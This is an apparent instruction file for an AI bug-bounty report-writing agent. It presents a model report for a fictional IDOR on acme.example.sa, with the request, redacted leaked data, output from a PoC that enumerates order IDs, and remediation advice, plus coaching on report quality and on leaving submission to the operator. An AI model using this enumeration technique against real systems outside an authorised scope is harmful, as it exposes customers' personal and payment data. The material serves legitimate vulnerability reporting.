# BUGBOUNTY.SA — GOLD-STANDARD REPORT (read this, then write one like it)

HOW TO USE THIS FILE (report-writer agent, read first):
- This is a MODEL of what a complete, accept-on-sight Bugbounty.sa report looks
  like. READ IT IN FULL, then write YOUR finding to the same shape and standard.
- Do NOT copy its host, paths, IDs, payloads, numbers, or wording. Every one of
  those is fake filler for a fictional target (`acme.example.sa`). Copying them
  produces a false report. Reuse only the STRUCTURE and the QUALITY BAR.
- The MODEL REPORT block below (between the two `====` rulers) is the copy-ready
  deliverable: `# Title` + `## Summary` / `## Proof of Concept` / `## Impact` /
  `## Remediation`, the exact sections `bbsa` maps to platform fields. Your
  finding's `description` must be this shape.
- Everything AFTER the second ruler ("WHY THIS PASSES") is coaching for you. It
  is NOT part of a report — never paste it into a finding or a bbsa draft.
- Format rules live in `report-style-bugbountysa.txt`; the lifecycle/verdict
  contract lives in `rules/reporting.md`. This file is the worked example that
  ties them together. When they disagree, program policy wins.

The bar: a triager reproduces the bug from your words alone, in minutes, never
has to ask a follow-up, and can answer "what can the attacker DO right now?" from
sentence one. Under ~600 words of body. One root-cause vulnerability. Written to
a person.

Draft metadata for the model below (passed to `bbsa reports draft` as flags, or
as `key: value` frontmatter — not part of the rich-text body):

    program:   <PID>
    domain:    https://acme.example.sa
    endpoint:  /api/v1/orders/{id}
    type:      Insecure Direct Object Reference (IDOR)   # must match `bbsa reports types` exactly
    parameter: id

====================================================================
# IDOR in GET /api/v1/orders/{id} discloses any customer's order, address, and full card BIN

## Summary
An authenticated customer can read **any other customer's order** — billing name,
full postal address, phone, email, and the card BIN + last four — by changing the
numeric `id` in `GET /api/v1/orders/{id}`. The endpoint authenticates the caller
but never checks that the order belongs to them. Order IDs are sequential, so the
entire order table is enumerable from a single low-privilege account.

**Severity: High.** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N = 7.1 (High)` —
network, low complexity, only a self-registered account required, no user
interaction, high confidentiality impact across all customers.

## Proof of Concept
Precondition: one ordinary account (self-registered at `/signup`). No admin role,
no victim interaction, no leaked ID needed — IDs are sequential.

1. Log in as the attacker and place one order to learn your own order ID (`10007`)
   and confirm the response shape.
2. Request a **neighbouring** ID you do not own:

```
GET /api/v1/orders/10001 HTTP/1.1
Host: acme.example.sa
Authorization: Bearer <ATTACKER_ACCESS_TOKEN>
```

3. The server returns another customer's order in full:

```
HTTP/1.1 200 OK
Content-Type: application/json

{
  "id": 10001,
  "customer": "Sara A.",
  "email": "s****@example.com",
  "phone": "+9665XXXXX210",
  "address": "Riyadh, Al-Olaya, [redacted] St, Bldg 4",
  "total": "412.00 SAR",
  "card": { "bin": "457173", "last4": "0042", "brand": "visa" }
}
```

4. Decrementing/incrementing `id` walks the whole table. Executed PoC
   (`poc_<id>_orders_idor.py`, run against the in-scope host) enumerated IDs
   10001–10010 from the attacker account and recovered 10 distinct customers:

```
$ TARGET=https://acme.example.sa ATTACKER_TOKEN=*** python3 poc_<id>_orders_idor.py
[+] own order 10007 -> 200 (baseline)
[+] 10001 -> 200  leaked: Sara A. / s****@example.com / card 457173..0042
[+] 10002 -> 200  leaked: [redacted] / card 431307..1120
...
[+] 10010 -> 200  leaked 10/10 foreign orders; 0 authz failures
RESULT: VULNERABLE (cross-customer read confirmed)
```

Testing stopped at 10 records; no data was modified or exfiltrated beyond the
minimum needed to prove cross-customer read.

## Impact
Any self-registered customer can read every other customer's PII and partial
payment-card data with a single authenticated request, iterated over sequential
IDs. This is a bulk confidentiality breach of the full order table — names,
addresses, phone numbers, emails, and card BIN + last four for all customers —
exploitable at scale with no privileged access and no victim interaction.

## Remediation
Enforce object-level authorization on `GET /api/v1/orders/{id}`: reject (404/403)
unless the order's `customer_id` equals the authenticated principal. Apply the
same ownership check to every `/orders/*` verb (GET/PATCH/DELETE), not just this
path. Verify with a regression test that account A receives 403/404 for account
B's order ID. Sequential IDs are secondary — the fix is the authorization check,
not switching to UUIDs.
====================================================================

WHY THIS PASSES (coaching — never goes in a report)

- Impact-first: sentence one says what the attacker GETS (any customer's order +
  PII + card BIN), not "the endpoint is vulnerable". A triager answers "so what?"
  immediately.
- Standalone, right now: an attacker with only a self-registered account
  reproduces it. No leaked ID, no chain, no victim click. That is what turns an
  IDOR observation into a confirmed High. If it needed a UUID you already knew,
  it would be an observation, not a finding — say so instead of inflating.
- Proof, not status codes: the response body shows real leaked fields (redacted),
  and the executed PoC output proves it repeats across IDs. "200 OK" alone proves
  nothing.
- Severity is justified, not asserted: a CVSS vector + score + one-line rationale,
  placed in Summary because the platform has no severity field (badge shows
  Unspecified until triage — never promise a number the platform will display).
- Redaction: PII masked (`s****@`, `+9665XXXXX210`), card shown as BIN+last4 only,
  never a full PAN, never a credential. Prove the class of data without leaking a
  real person's data into the report.
- Root-cause remediation: names the missing object-level authz and tells them to
  fix every sibling verb + add a regression test — not "use UUIDs" (that hides the
  bug, it doesn't fix it).
- Format that survives Quill: h2/h3 sections, bold, fenced code, one-level list.
  No tables, no embedded images, no italic-only emphasis. Each field stays under
  the 5000-char stored-HTML cap — trim the response to the lines that prove it.
- The bbsa deliverable: draft it (`bbsa reports draft ...`), then
  `bbsa reports push <id> --dry-run --agree` and confirm summary/poc/impact/
  remediation are rendered HTML (no literal `**`, `##`, or ```), attach only the
  screenshot(s)/PDF (PoC script + JSON go inline as fenced blocks). Record the
  draft ID + path in the handoff. Never push — the operator does, once.

ADAPT PER BUG CLASS (same bar, different proof):
- XSS: prove script execution in a real browser context (alert is weak; show
  cookie/token theft or an action performed as the victim), name the sink.
- SSRF: prove reach with OOB or in-band evidence; if blind with no data return,
  it is an observation + chain hypothesis, not a standalone High.
- Auth/IDOR/BOLA: two accounts, show A reading/writing B's object, show the
  missing check.
- Business logic: show the money/quota/state that moved and the before/after.
Whatever the class: exact request(s), real response, executed PoC + output,
quantified impact, root-cause fix. No scanner output as the body.
